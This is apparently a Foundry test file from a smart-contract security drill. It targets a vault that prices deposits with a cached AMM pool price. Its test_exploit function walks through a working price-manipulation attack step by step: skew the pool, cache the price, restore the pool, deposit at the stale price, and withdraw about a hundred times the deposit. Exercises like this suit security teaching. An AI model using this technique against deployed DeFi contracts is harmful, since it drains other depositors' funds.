// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {VaultStrategy, IPool} from "../../src/DexAmmLogic/VaultStrategy.sol";
import {DrillToken} from "../../src/DrillToken.sol";

contract VaultStrategyTest is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    VaultStrategy vault;
    DrillToken tokenA;
    DrillToken tokenB;
    Pool pool;

    function setUp() public {
        tokenA = new DrillToken();
        tokenB = new DrillToken();

        pool = new Pool(address(tokenA), address(tokenB));

        // Fund the pool to match its initial reserves
        deal(address(tokenA), address(pool), 1_000e18);
        deal(address(tokenB), address(pool), 1_000e18);

        vault = new VaultStrategy(address(tokenA), address(tokenB), address(pool));

        // Fund the attacker
        deal(address(tokenA), player, 1_000e18);
        deal(address(tokenB), player, 9_000e18);

        // Fund the strategy's withdrawal liquidity (other depositors' money)
        deal(address(tokenA), address(vault), 500_000e18);
    }

    function test_deposit() public {
        uint256 amount = 100e18;

        startHoax(player);
        tokenA.approve(address(vault), amount);
        vault.deposit(amount);
        vm.stopPrank();

        console2.log("User deposit credit:", vault.userDeposits(player));
        console2.log("Cached price:", vault.cachedPriceA());

        assertEq(vault.userDeposits(player), amount); // price is 1, so credit equals the deposit
        assertEq(vault.cachedPriceA(), 1e18);
    }

    function test_withdraw() public {
        startHoax(player);
        tokenA.approve(address(vault), 100e18);
        vault.deposit(100e18);
        uint256 credit = vault.userDeposits(player);
        vault.withdraw(credit);
        vm.stopPrank();

        assertEq(tokenA.balanceOf(player), 1_000e18); // an honest user gets back exactly what they put in
    }

    function test_exploit() public {
        startHoax(player);

        // 1. Manipulate the pool price using tokenB: 9000 B in, 900 A out
        tokenB.approve(address(pool), 9_000e18);
        uint256 tokenOut = pool.swapBForA(9_000e18);
        console2.log("TokenA received from swap:", tokenOut);

        // 2. Cache the manipulated price
        vault.refreshPrice();
        console2.log("Manipulated cached price:", vault.cachedPriceA());
        assertEq(vault.cachedPriceA(), 100e18);

        // 3. Restore the pool price
        tokenA.approve(address(pool), tokenOut);
        pool.swapAForB(tokenOut);
        (uint256 resA, uint256 resB) = pool.getReserves();
        console2.log("Restored pool price:", resB * 1e18 / resA);
        assertEq(resB * 1e18 / resA, 1e18); // pool is back to normal, the cached price is not

        // 4. Deposit 1000 tokenA at the stale manipulated price
        tokenA.approve(address(vault), 1_000e18);
        vault.deposit(1_000e18);
        console2.log("Attacker deposit credit:", vault.userDeposits(player));
        assertEq(vault.userDeposits(player), 100_000e18); // credit for 1000 A is 100,000 B

        // 5. Refresh the cached price back to normal
        vault.refreshPrice();
        console2.log("Normal cached price:", vault.cachedPriceA());
        assertEq(vault.cachedPriceA(), 1e18);

        // 6. Withdraw the inflated credit
        uint256 credit = vault.userDeposits(player);
        vault.withdraw(credit);
        console2.log("Final attacker tokenA:", tokenA.balanceOf(player));
        vm.stopPrank();

        assertEq(tokenA.balanceOf(player), 100_000e18); // started with 1000, ends with 100,000
        assertEq(tokenB.balanceOf(player), 9_000e18); // the manipulation cost nothing in tokenB
    }
}

contract Pool is IPool {
    using SafeERC20 for IERC20;

    IERC20 public tokenA;
    IERC20 public tokenB;

    uint256 public reserveA = 1_000e18;
    uint256 public reserveB = 1_000e18;

    constructor(address _tokenA, address _tokenB) {
        tokenA = IERC20(_tokenA);
        tokenB = IERC20(_tokenB);
    }

    function getReserves() external view returns (uint256, uint256) {
        return (reserveA, reserveB);
    }

    // Buy tokenA using tokenB
    function swapBForA(uint256 amountIn) external returns (uint256 tokenOut) {
        tokenB.safeTransferFrom(msg.sender, address(this), amountIn);

        tokenOut = (amountIn * reserveA) / (reserveB + amountIn);
        require(tokenOut > 0, "Zero output");

        reserveB += amountIn;
        reserveA -= tokenOut;

        tokenA.safeTransfer(msg.sender, tokenOut);
    }

    // Buy tokenB using tokenA
    function swapAForB(uint256 amountIn) external returns (uint256 tokenOut) {
        tokenA.safeTransferFrom(msg.sender, address(this), amountIn);

        tokenOut = (amountIn * reserveB) / (reserveA + amountIn);
        require(tokenOut > 0, "Zero output");

        reserveA += amountIn;
        reserveB -= tokenOut;

        tokenB.safeTransfer(msg.sender, tokenOut);
    }
}